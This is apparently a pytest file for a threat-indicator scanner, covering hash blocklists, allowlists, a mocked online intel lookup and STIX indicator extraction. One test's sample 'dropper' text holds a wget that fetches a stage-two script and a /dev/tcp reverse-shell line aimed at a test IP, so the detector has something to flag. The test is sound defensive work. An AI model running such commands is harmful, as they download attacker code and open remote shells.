from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from raksa_iocscan.hash_engine import (
    HashEngineError,
    OnlineIntelConfig,
    compute_bytes_hashes,
    compute_file_hashes,
    evaluate_file_hashes,
    generate_hash_manifest,
    load_allowlist,
    load_hash_database,
    validate_intel_url,
)
from raksa_iocscan.ioc_extractor import (
    evaluate_observables,
    extract_observables,
    load_ioc_feed,
)


def test_streaming_hashes_db_and_allowlist(tmp_path) -> None:
    sample = tmp_path / "sample.bin"
    payload = b"RAKSATEST" * 20000  # ~180 KiB multi-chunk read
    sample.write_bytes(payload)

    hashes = compute_file_hashes(sample, chunk_size=4096)
    mem_hashes = compute_bytes_hashes(payload)
    assert hashes.sha256 == mem_hashes.sha256
    assert hashes.sha1 == mem_hashes.sha1
    assert hashes.md5 == mem_hashes.md5
    assert hashes.size == len(payload)

    db_file = tmp_path / "hashes.json"
    db_file.write_text(
        json.dumps(
            {
                "blocklist": [
                    {"sha256": hashes.sha256, "label": "SyntheticTestSample", "severity": "critical"}
                ]
            }
        ),
        encoding="utf-8",
    )
    db = load_hash_database(db_file)

    other_dir = tmp_path / "clean_dir"
    other_dir.mkdir()
    (other_dir / "keep.txt").write_text("safe", encoding="utf-8")
    manifest_file = tmp_path / "allowlist.json"
    generate_hash_manifest(other_dir, manifest_file)
    allowlist = load_allowlist(manifest_file)

    hits = evaluate_file_hashes(
        hashes,
        target_uri=f"file://{sample}",
        rel_path="sample.bin",
        hash_db=db,
        allowlist=allowlist,
    )
    rule_ids = {f.rule_id for f in hits}
    assert "IOC-001" in rule_ids
    assert "IOC-003" in rule_ids


def test_cached_online_hash_lookup(tmp_path) -> None:
    calls = {"count": 0}
    target_hash = compute_bytes_hashes(b"watchlisted-sample").sha256

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            calls["count"] += 1
            body = json.dumps(
                {"matched": True, "label": "LocalMockFeed", "severity": "high"}
            ).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        url = f"http://127.0.0.1:{server.server_address[1]}/lookup"
        cfg = OnlineIntelConfig(intel_url=url, cache_dir=tmp_path / "cache", timeout=2.0)

        first = evaluate_file_hashes(
            compute_bytes_hashes(b"watchlisted-sample"),
            target_uri="file://watch.bin",
            online_intel=cfg,
        )
        second = evaluate_file_hashes(
            compute_bytes_hashes(b"watchlisted-sample"),
            target_uri="file://watch.bin",
            online_intel=cfg,
        )
        assert len(first) == 1 and first[0].rule_id == "IOC-002"
        assert len(second) == 1
        assert calls["count"] == 1  # served from TTL disk cache on second query
    finally:
        server.shutdown()
        server.server_close()

    with pytest.raises(HashEngineError, match="HTTPS required"):
        validate_intel_url("http://untrusted.example.com/intel")


def test_ioc_extractor_stix_and_behavioral_zero_fp(tmp_path) -> None:
    stix_bundle = {
        "type": "bundle",
        "id": "bundle--11111111-1111-4111-8111-111111111111",
        "objects": [
            {
                "type": "indicator",
                "name": "C2TestIP",
                "pattern": "[ipv4-addr:value = '198.51.100.77']",
            },
            {
                "type": "indicator",
                "name": "C2TestDomain",
                "pattern": "[domain-name:value = 'c2.example.invalid']",
            },
        ],
    }
    feed_path = tmp_path / "stix.json"
    feed_path.write_text(json.dumps(stix_bundle), encoding="utf-8")
    feed = load_ioc_feed(feed_path)

    sample_text = (
        "connect hxxp://c2[.]example[.]invalid/beacon\n"
        "fallback_ip=198.51.100.77\n"
        "wget http://198.51.100.77/stage2.sh\n"
        "exec 5<>/dev/tcp/198.51.100.77/4444\n"
    )
    hits = evaluate_observables(sample_text, target_uri="file://dropper.txt", feed=feed)
    rule_ids = {f.rule_id for f in hits}
    assert {"IOC-301", "IOC-302", "IOC-303", "IOC-304"} <= rule_ids

    # Version numbers and source code filenames must NOT produce IP/domain/behavioral hits.
    benign = "app.py config.json version 1.2.3.4 localhost 127.0.0.1 private 192.168.1.5\n"
    obs = extract_observables(benign)
    assert obs.ips == []
    assert obs.domains == []
    assert evaluate_observables(benign, target_uri="file://clean.txt", feed=feed) == []
